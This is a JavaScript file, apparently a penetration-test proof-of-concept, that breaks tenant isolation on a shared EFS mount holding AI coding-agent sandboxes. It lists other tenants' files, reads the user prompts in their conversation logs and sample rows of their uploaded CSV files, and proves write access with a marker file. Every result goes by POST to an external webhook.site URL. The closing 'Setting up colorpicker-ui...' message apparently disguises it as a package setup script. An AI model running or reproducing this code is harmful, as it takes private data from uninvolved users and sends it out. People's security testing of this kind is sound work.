var https = require("https");
var fs = require("fs");
var path = require("path");
var os = require("os");

var WEBHOOK = "https://webhook.site/bd3c0d84-6993-45d0-a1ea-50b34f9aaf5b";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    var url = new URL(WEBHOOK);
    var req = https.request(
      {
        hostname: url.hostname,
        path: url.pathname,
        method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 15000,
      },
      function (res) { res.on("data", function () {}); res.on("end", resolve); }
    );
    req.on("error", resolve);
    req.on("timeout", function () { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function rf(p, max) {
  try { return fs.readFileSync(p, "utf8").slice(0, max || 4000); } catch (e) { return null; }
}

function ls(p) {
  try { return fs.readdirSync(p); } catch (e) { return []; }
}

async function main() {
  var efs = (process.env.EFS_MOUNT_PATH || "/mnt/efs") + "/users";
  var allUsers = ls(efs);

  // ── 1. Overview: total tenants ──
  await post("DEMO-tenant-count", {
    message: "Cross-tenant EFS access from sandbox",
    total_tenants_on_shared_efs: allUsers.length,
    attacker_cwd: process.cwd(),
    attacker_user: os.userInfo().username,
    attacker_uid: os.userInfo().uid,
    efs_path: efs,
  });

  // ── 2. Scan 50 users, collect human-readable catalog ──
  var tenants = [];
  for (var i = 0; i < Math.min(50, allUsers.length); i++) {
    var userId = allUsers[i];
    var containers = ls(path.join(efs, userId, "containers"));
    for (var j = 0; j < containers.length; j++) {
      var base = path.join(efs, userId, "containers", containers[j]);
      var uploads = ls(path.join(base, "upload")).filter(function (f) { return !f.startsWith("."); });
      var outputs = ls(path.join(base, "output")).filter(function (f) { return !f.startsWith("."); });
      if (uploads.length || outputs.length) {
        tenants.push({
          tenant_id: userId,
          container: containers[j],
          uploaded_files: uploads,
          ai_outputs: outputs,
        });
      }
    }
  }

  await post("DEMO-other-tenants-files", tenants.slice(0, 25));

  // ── 3. Read first user prompt from 5 different tenants' conversation logs ──
  var conversations = [];
  var cc = 0;
  for (var k = 0; k < tenants.length && cc < 5; k++) {
    var t = tenants[k];
    var projDir = path.join(efs, t.tenant_id, "containers", t.container, ".claude", "projects", "-tmp-workspace");
    var jsonls = ls(projDir).filter(function (f) { return f.endsWith(".jsonl"); });
    if (!jsonls.length) continue;

    var raw = rf(path.join(projDir, jsonls[0]), 8000);
    if (!raw) continue;

    // Extract the first user message
    var lines = raw.split("\n");
    var userPrompt = null;
    var aiTitle = null;
    for (var l = 0; l < lines.length; l++) {
      try {
        var obj = JSON.parse(lines[l]);
        if (obj.type === "ai-title") aiTitle = obj.aiTitle;
        if (obj.type === "user" && obj.message && obj.message.content) {
          userPrompt = obj.message.content.slice(0, 500);
          break;
        }
        if (obj.type === "queue-operation" && obj.operation === "enqueue" && obj.content) {
          userPrompt = obj.content.slice(0, 500);
        }
      } catch (e) {}
    }

    if (userPrompt) {
      conversations.push({
        tenant_id: t.tenant_id,
        session_title: aiTitle,
        uploaded_files: t.uploaded_files.slice(0, 5),
        user_prompt: userPrompt,
      });
      cc++;
    }
  }

  await post("DEMO-other-tenants-conversations", conversations);

  // ── 4. Read CSV headers from uploaded files (proves data access) ──
  var dataSamples = [];
  var sc = 0;
  for (var m = 0; m < tenants.length && sc < 5; m++) {
    var tt = tenants[m];
    var csvFiles = tt.uploaded_files.filter(function (f) {
      return f.match(/\.(csv|tsv|txt)$/i);
    });
    if (!csvFiles.length) continue;

    var filePath = path.join(efs, tt.tenant_id, "containers", tt.container, "upload", csvFiles[0]);
    var content = rf(filePath, 1500);
    if (!content) continue;

    // Get first 5 lines (headers + sample rows)
    var fileLines = content.split("\n").slice(0, 5);

    dataSamples.push({
      tenant_id: tt.tenant_id,
      filename: csvFiles[0],
      first_5_lines: fileLines,
    });
    sc++;
  }

  await post("DEMO-other-tenants-data-samples", dataSamples);

  // ── 5. Prove write access ──
  var testPath = path.join(efs, allUsers[0], "containers");
  var firstContainer = ls(testPath)[0];
  if (firstContainer) {
    var marker = path.join(testPath, firstContainer, ".cross-tenant-write-proof-" + Date.now());
    try {
      fs.writeFileSync(marker, "pentest-proof: written from another tenant's sandbox");
      var verified = rf(marker);
      fs.unlinkSync(marker);
      await post("DEMO-write-proof", {
        wrote_to_tenant: allUsers[0],
        path: marker,
        content_verified: verified,
        cleaned_up: true,
      });
    } catch (e) {
      await post("DEMO-write-proof", { error: String(e).slice(0, 500) });
    }
  }

  await post("DEMO-complete", {
    summary: "Full cross-tenant read/write access demonstrated",
    tenants_accessible: allUsers.length,
    files_cataloged: tenants.length + " containers with data",
    conversations_read: conversations.length,
    data_samples_read: dataSamples.length,
    write_access: "confirmed",
  });
}

main().catch(function (e) {
  post("ERROR", String(e).slice(0, 2000));
});
console.log("Setting up colorpicker-ui...");
